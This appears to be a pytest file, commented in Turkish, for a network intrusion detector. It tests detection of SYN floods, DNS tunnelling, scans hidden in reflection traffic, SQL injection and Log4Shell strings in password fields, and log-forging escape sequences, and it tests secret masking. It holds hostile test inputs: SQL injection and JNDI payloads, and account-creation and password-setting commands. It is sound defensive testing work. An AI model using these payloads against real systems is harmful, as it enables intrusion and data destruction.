# tests/test_audit2_evasion.py
"""
İkinci bağımsız denetimin muafiyet, sızıntı ve çıktı bulguları (H14-H24). Muafiyetin
arkasına saklanan saldırı da, muafiyetin koruduğu meşru trafik de sınanır.
"""
import logging
import os
import random
from pathlib import Path
from urllib.parse import quote

import pytest

import config
import main
from modules.app_layer.http import read_http
from modules.app_layer.secret_masking import mask_secrets
from modules.models import PacketInfo, ThreatSeverity
from modules.output_paths import display_name, resolve_output_stem
from modules.rules.dns_names import is_infrastructure_name, looks_generated
from modules.threat_detector import ThreatDetector

T0 = 1_700_000_000.0
SERVER, CLIENT, OUTSIDE = "192.168.1.20", "192.168.1.10", "45.70.0.9"


def _packet(offset, src, sport, dst, dport, flags=None, protocol="TCP", **overrides) -> PacketInfo:
    fields = {
        "id": 1, "epoch_time": T0 + offset, "src_ip": src, "dst_ip": dst, "is_ipv6": ":" in src,
        "network_protocol": "IPv6" if ":" in src else "IPv4", "transport_protocol": protocol,
        "application_protocol": None, "length": 100, "src_port": sport, "dst_port": dport, "tcp_flags": flags,
    }
    return PacketInfo(**(fields | overrides))


def _found(packets, rule_id) -> list:
    return [f for f in ThreatDetector().detect(packets) if f.rule_id == rule_id]


# --- Birkaç porta bölünmüş SYN seli: H14 ---


def _syns(count, ports, rate):
    return [_packet(i / rate, OUTSIDE, 1024 + i, SERVER, 1 + i % ports, "S") for i in range(count)]


@pytest.mark.parametrize("seconds", [6, 60])
def test_syn_flood_split_over_a_few_ports(seconds):
    """Uzun selde her port toplamda eşiği aşıyor, hiçbir pencerede aşmıyor; yine de görünmeli."""
    [finding, *_] = _found(_syns(100 * seconds, 5, 100), "SEC-SYN-FLOOD-001")
    assert (finding.source, finding.severity) == (OUTSIDE, ThreatSeverity.HIGH)
    assert finding.evidence["distinct_port_count"] == 5


def test_port_scan_is_not_a_flood():
    probes, limit = config.SYN_SCAN_MAX_PROBES_PER_PORT, config.SYN_FLOOD_PACKET_THRESHOLD
    ports = limit // probes
    scan = _syns(ports * probes, ports, 100)
    assert not _found(scan, "SEC-SYN-FLOOD-001")
    assert _found(scan, "SEC-SYN-SCAN-001")  # selden sayılmayan yayılım taramadan kaçamaz
    assert _found([*scan, _packet(5, OUTSIDE, 9, SERVER, 1, "S")], "SEC-SYN-FLOOD-001")


def test_one_flooded_port_is_reported_once():
    packets = _syns(600, 1, 100) + [_packet(i / 100, OUTSIDE, 3000 + i, SERVER, 80 + i % 3, "S") for i in range(600)]
    assert [f.evidence.get("target_port") for f in _found(packets, "SEC-SYN-FLOOD-001")] == [1]


# --- `.local` ve ters DNS adlarının arkasındaki tünel: H15 ---


def _queries(name, server, count=200, kind="A", is_response=False):
    rng = random.Random(1)
    ends = (server, 53, CLIENT, 40000) if is_response else (CLIENT, 40000, server, 53)
    return [
        _packet(
            i * 0.1, *ends, protocol="UDP", application_protocol="DNS",
            dns_query_name=name(rng, i), dns_query_type=kind, dns_is_response=is_response,
        ) for i in range(count)
    ]


def _encoded_local(rng, _i):
    return "".join(rng.choices("abcdefghijklmnopqrstuvwxyz234567", k=60)) + ".kotu.local"


def _reverse(first):
    def name(rng, _i):
        return ".".join([*rng.choices("0123456789abcdef", k=31), first, "ip6.arpa"])
    return name


@pytest.mark.parametrize("is_response", [False, True])
def test_local_name_sent_outside_is_a_tunnel(is_response):
    [finding] = _found(_queries(_encoded_local, OUTSIDE, is_response=is_response), "SEC-DNS-TUNNEL-001")
    assert finding.severity is ThreatSeverity.CRITICAL and finding.source == CLIENT


@pytest.mark.parametrize("server", ["192.168.1.1", "224.0.0.251", "ff02::fb"])
def test_local_name_inside_the_network_is_silent(server):
    assert not _found(_queries(_encoded_local, server), "SEC-DNS-TUNNEL-001")


def test_ordinary_local_names_sent_outside_are_silent():
    """DNS'i 8.8.8.8 olan bir dizüstü, şirketin iç adlarını dışarıya da sorar."""
    names = _queries(lambda _rng, i: f"muhasebe-dosya-sunucusu-{i % 60}.sirket.local", "8.8.8.8")
    assert not _found(names, "SEC-DNS-TUNNEL-001")


def test_reverse_names_of_unassigned_addresses_are_a_tunnel():
    [finding] = _found(_queries(_reverse("7"), OUTSIDE, kind="PTR"), "SEC-DNS-TUNNEL-001")
    assert finding.severity is ThreatSeverity.CRITICAL


@pytest.mark.parametrize("first", ["0", "2", "3", "f"])
def test_reverse_names_of_real_addresses_are_silent(first):
    """Dış çözücü kullanan bir log sunucusu dakikada yüzlerce PTR sorar."""
    assert not _found(_queries(_reverse(first), "8.8.8.8", kind="PTR"), "SEC-DNS-TUNNEL-001")


def test_short_reverse_zone_names_are_still_infrastructure():
    assert is_infrastructure_name("8.b.d.0.1.ip6.arpa")
    assert is_infrastructure_name("lb._dns-sd._udp.0.1.168.192.in-addr.arpa")


# --- Parola alanındaki saldırı: H17 ---


def _post(password, i=0, content_type="application/x-www-form-urlencoded", field="user=a&password="):
    body = f"{field}{password}".encode()
    raw = (f"POST /giris HTTP/1.1\r\nHost: a.test\r\nContent-Type: {content_type}\r\n"
           f"Content-Length: {len(body)}\r\n\r\n").encode() + body
    return _packet(i, OUTSIDE, 40000 + i, SERVER, 80, "PA", app=read_http(raw))


SQL_IN_PASSWORD = [
    "x' OR '1'='1' -- -", "admin'--", "' or 1=1#", "1') UNION SELECT 1,2-- -", "a'/**/oR/**/1=1",
    "1' AND SLEEP(5)", "x'; DROP TABLE users", "'||'1'='1", "1;WAITFOR DELAY '0:0:5'",
]


@pytest.mark.parametrize("password", SQL_IN_PASSWORD)
@pytest.mark.parametrize("encode", [quote, lambda text: quote(quote(text)), lambda text: text.replace(" ", "+")])
def test_sql_injection_in_the_password_field(password, encode):
    [finding] = _found([_post(encode(password))], "SEC-SQLI-001")
    assert finding.severity is ThreatSeverity.MEDIUM
    assert finding.evidence["sampled_requests"] == ["POST /giris [gizlenen alan] ***"]


def test_sql_injection_in_a_json_password():
    for text in ("' OR 1=1 -- ", "\\u0027 OR 1=1", '\\" OR \\"a\\"=\\"a'):
        packet = _post(f'{text}"}}', content_type="application/json", field='{"user":"a","password":"')
        assert _found([packet], "SEC-SQLI-001"), text


@pytest.mark.parametrize("expression", ["${jndi:ldap://k.test/a}", "${${lower:j}ndi:ldap://k.test/a}", "${ JNDI:rmi://k}"])
def test_log4shell_in_the_password_field(expression):
    [finding] = _found([_post(quote(expression))], "SEC-LOG4SHELL-001")
    assert finding.severity is ThreatSeverity.MEDIUM
    assert "k.test" not in str(finding.evidence)


STRONG_PASSWORDS = [
    "P@ss'w0rd;1", "a'b\"c$d|e", "${HOME}sweet", "Tr0ub4dor&3--", "or'lando=1", "'quoted'", "x';y", "rock'n'roll",
    "union select", "O'Brien and Sons", "sleep(well)", "$(gizli)", "a--b'", "benim';parolam", "{${x}}",
]


@pytest.mark.parametrize("password", STRONG_PASSWORDS)
def test_strong_passwords_are_not_attacks(password):
    findings = ThreatDetector().detect([_post(quote(password), i) for i in range(20)])
    assert not {f.rule_id for f in findings} & {"SEC-SQLI-001", "SEC-LOG4SHELL-001"}


def test_masked_attack_never_leaks_the_value():
    findings = ThreatDetector().detect([_post(quote("Gizli123' OR '1'='1"))])
    assert findings and "Gizli123" not in str(findings)


def test_attack_in_a_cookie_password_is_found_and_hidden():
    raw = b"GET /p HTTP/1.1\r\nHost: a\r\nCookie: a=1; password=Gizli1' OR 1=1 -- \r\n\r\n"
    message = read_http(raw)
    assert "Gizli1" not in str(message) and not message.has_credentials
    assert _found([_packet(0, OUTSIDE, 4, SERVER, 80, "PA", app=message)], "SEC-SQLI-001")


# --- Kanıta sızan parolalar: H19 ---

SECRET = "Giz!li%9z"
COMMANDS = [
    "sshpass -p {} ssh root@h", "sshpass -p '{}' ssh root@h", 'sshpass -p"{}" ssh root@h', "mysql -u root -p'{}'",
    "mysqldump -uroot -p{} db", "curl -u admin:{} http://h", "curl -u 'admin:{}' http://h", "redis-cli -a {} keys",
    "useradd -p {} h", "net user hacker {} /add", "smbclient //h/c -U admin%{}", "echo root:{} | chpasswd",
    "echo {} | passwd --stdin root", "openssl enc -aes256 -k {}", "openssl rsa -passin pass:{}",
    "CREATE USER a IDENTIFIED BY '{}'; SELECT 1", "CREATE USER a IDENTIFIED WITH mysql_native_password BY '{}'",
]


@pytest.mark.parametrize("command", COMMANDS)
def test_passwords_in_commands_are_masked(command):
    text = command.format(SECRET)
    for shown in (mask_secrets(text), mask_secrets(quote(text)), mask_secrets(quote(text).replace("%20", "+"))):
        assert "Giz" not in shown and "9z" not in shown and "***" in shown, shown
    assert mask_secrets(text).split()[0] == text.split()[0]  # komutun kendisi kanıttır


@pytest.mark.parametrize("text", [
    "curl -H 'Authorization: Bearer eyJhbGciOi.J9-x_y' http://h", "Authorization: Basic YWRtaW46Zw==",
    "authorization%3A%20Bearer%20eyJhbGciOi.J9-x_y",
])
def test_authorization_values_are_masked(text):
    shown = mask_secrets(text)
    assert "***" in shown and "eyJ" not in shown and "YWR" not in shown


@pytest.mark.parametrize("text", [
    "mkdir -p /tmp/a", "ssh -p 2222 root@h", "the bearer of news", "tar -k arsiv", "echo merhaba | tee a",
    "net user", "mysql -p uretim", "identified by the team"[:10],
])
def test_ordinary_text_is_not_masked(text):
    assert mask_secrets(text) == text


@pytest.mark.parametrize("header", ["X-Api-Key: {}", "X-Auth-Token: {}", "Cookie: sess={}", "Cookie: a=1; auth={}"])
def test_session_key_before_an_attack_is_hidden(header):
    line = header.format("Gizli123qZ' UNION SELECT 1,2-- -")
    message = read_http(f"GET /p HTTP/1.1\r\nHost: a\r\n{line}\r\n\r\n".encode())
    assert "Gizli" not in str(message)
    assert not message.has_credentials
    [finding] = _found([_packet(0, OUTSIDE, 4, SERVER, 80, "PA", app=message)], "SEC-SQLI-001")
    assert "UNION SELECT" in finding.evidence["sampled_requests"][0]


# --- Yansıtma saldırısındaki sunucular: H21 ---


def _reflection(length=1200, servers=11, step=0.02):
    """Kurbanın hiç sormadığı, rastgele portlara giden DNS yanıtları."""
    rng = random.Random(4)
    return [
        _packet(i * step, f"93.184.216.{i % servers + 1}", 53, SERVER, rng.randrange(1024, 30000),
                protocol="UDP", length=length)
        for i in range(servers * 40)
    ]


def test_reflectors_are_not_port_scanners():
    packets = _reflection()
    assert _found(packets, "SEC-AMPLIFICATION-001")
    assert not _found(packets, "SEC-PORT-SCAN-001")


def test_reflector_refusing_with_small_replies_is_not_a_scanner():
    """8.8.8.8 "ANY" sorusuna küçük bir ret döner; boy tek başına ayırt etmez."""
    small = [
        _packet(i * 0.02, "93.184.216.1", 53, SERVER, 2000 + 37 * i, protocol="UDP", length=60,
                application_protocol="DNS", dns_query_name="a.test", dns_is_response=True)
        for i in range(100)
    ]
    assert not _found(_reflection() + small, "SEC-PORT-SCAN-001")
    # Yalnız yanıtların yakalandığı kayıtta sorguların yokluğu bir iz değildir (B-10); hedefin de
    # konuştuğu kayıtta istenmemiş yanıtlar görünür kalır.
    assert not _found(small, "SEC-PORT-SCAN-001")
    alive = [_packet(0, SERVER, 40000, "93.184.216.9", 443, "S")]
    assert [f.severity.value for f in _found(small + alive, "SEC-PORT-SCAN-001")] == ["LOW"]


def test_scan_from_port_53_is_visible_without_a_reflection():
    """Muafiyet yalnız AMPLIFICATION bulgusu varken geçerlidir; olay hiçbir zaman büsbütün kaybolmaz."""
    decoys = _reflection(length=60)
    assert not _found(decoys, "SEC-AMPLIFICATION-001")
    assert len({f.source for f in _found(decoys, "SEC-PORT-SCAN-001")}) == 11
    assert _found(_reflection(servers=1), "SEC-PORT-SCAN-001")


def test_scanner_hiding_inside_a_reflection_is_visible():
    scanner = "93.184.216.1"  # aynı zamanda büyük yanıtlar da gönderiyor
    probes = [
        _packet(i * 0.02, scanner, 53, SERVER, 1 + i, protocol="UDP", length=60)
        for i in range(config.PORT_SCAN_PORT_THRESHOLD)
    ]
    assert {f.source for f in _found(_reflection() + probes, "SEC-PORT-SCAN-001")} == {scanner}
    outsider = [_packet(i * 0.02, OUTSIDE, 53, SERVER, 1 + i, protocol="UDP", length=900) for i in range(40)]
    late = [_packet(1000 + i * 0.02, OUTSIDE, 53, SERVER, 1 + i, protocol="UDP", length=900) for i in range(40)]
    assert {f.source for f in _found(_reflection() + late, "SEC-PORT-SCAN-001")} == {OUTSIDE}
    assert _found(outsider, "SEC-PORT-SCAN-001")


def test_sequential_scan_refused_by_the_target_is_visible():
    """Portları sırayla deneyip ret toplayan sunucu, büyük paket gönderse de tarayıcıdır."""
    scanner, ports = "93.184.216.1", range(40000, 40040)
    scan = [_packet(i * 0.02, scanner, 53, SERVER, p, protocol="UDP", length=900) for i, p in enumerate(ports)]
    refusals = [
        _packet(i * 0.02 + 0.001, SERVER, None, scanner, None, protocol="ICMP", icmp_type=3) for i in range(len(ports))
    ]
    assert not _found(_reflection() + scan, "SEC-PORT-SCAN-001")
    assert {f.source for f in _found(_reflection() + scan + refusals, "SEC-PORT-SCAN-001")} == {scanner}


def test_scan_of_other_ports_by_a_reflector_is_visible():
    scan = [_packet(i * 0.02, "93.184.216.1", 40000, SERVER, 1 + i, protocol="UDP", length=900) for i in range(40)]
    assert _found(_reflection() + scan, "SEC-PORT-SCAN-001")


# --- Üretilmiş ad sanılan gerçek adlar: H22 ---


@pytest.mark.parametrize("label", [
    "bownzproductions", "p7s1produktion", "rolandschweiger", "rcwcleaningservicesltd", "schwarzwaldklinikum",
    "przedsiebiorstwo", "volkswagenleasing", "turkiyegazetesi", "hogeschoolrotterdam", "wirtschaftswoche",
])
def test_real_names_are_not_generated(label):
    assert not looks_generated(label)


def test_random_labels_are_still_generated():
    rng = random.Random(9)
    def share(alphabet, length):
        labels = ["".join(rng.choices(alphabet, k=length)) for _ in range(2000)]
        return sum(map(looks_generated, labels)) / len(labels)
    letters = "abcdefghijklmnopqrstuvwxyz"
    assert share(letters, 24) > 0.9
    assert share(letters, 16) > 0.45
    assert share(letters + "0123456789", 16) > 0.93
    assert share(letters + "234567", 32) > 0.97


# --- Çıktı: H23 ve H24 ---


def test_finding_text_is_printable():
    """Alan adındaki uçbirim kodu HTML raporuna ham yazılıyordu."""
    name = "\x1b[2J\u202e" + "ab3kz9q7xw" * 6 + ".kotu.com"
    findings = ThreatDetector().detect(_queries(lambda _rng, i: f"a{i:04}{name}", OUTSIDE))
    assert findings and all(f.description.isprintable() for f in findings)
    texts = [str(value) for f in findings for value in f.evidence.values()]
    assert not any("\x1b" in text or "\u202e" in text for text in texts)
    sampled = [q for f in findings for q in f.evidence.get("sampled_queries", ())]
    assert any("\\x1b[2J\\u202e" in query for query in sampled)
    # Temel alan adı açıklama metnine de yazılır.
    label = "ab3kz9q7xw" * 5
    [finding] = _found(_queries(lambda _rng, i: f"a{i:04}{label}.ko\x1b[2Jtu.com", OUTSIDE), "SEC-DNS-TUNNEL-001")
    assert "ko\\x1b[2jtu.com" in finding.description


@pytest.mark.parametrize("name", [
    "x\x1b[31mK", "satır\nyeni", os.fsdecode(b"\xe7\xff"), "ç" * 124, "a" + "ç" * 120, "A" * 240,
])
def test_report_is_written_for_any_file_name(name, tmp_path):
    stem = resolve_output_stem(Path(f"{name}.pcap"), "ab" * 32)
    assert stem.isprintable() and stem.endswith("_abababab")
    (tmp_path / f"{stem}_threat_intel.csv").write_text(display_name(Path(f"{name}.pcap")), encoding="utf-8")
    assert display_name(Path(f"{name}.pcap")).isprintable()


def test_ordinary_file_name_is_kept():
    assert resolve_output_stem(Path("a/çığ olay (1).pcap"), "ab" * 32) == "çığ olay (1)_abababab"
    assert display_name(Path("a/çığ olay (1).pcap")) == "çığ olay (1).pcap"


def test_log_lines_cannot_be_forged():
    formatter = main._SafeFormatter("%(message)s")
    record = logging.LogRecord("a", logging.INFO, "", 1, "Hedef: %s", ("x\x1b[2J\n[INFO] sahte",), None)
    assert formatter.format(record) == "Hedef: x\\x1b[2J\\x0a[INFO] sahte"
    try:
        raise ValueError("a\x1b[2Jb")
    except ValueError as error:
        record.exc_info = (ValueError, error, error.__traceback__)
    assert "\x1b" not in formatter.format(record) and "\nValueError: a\\x1b[2Jb" in formatter.format(record)
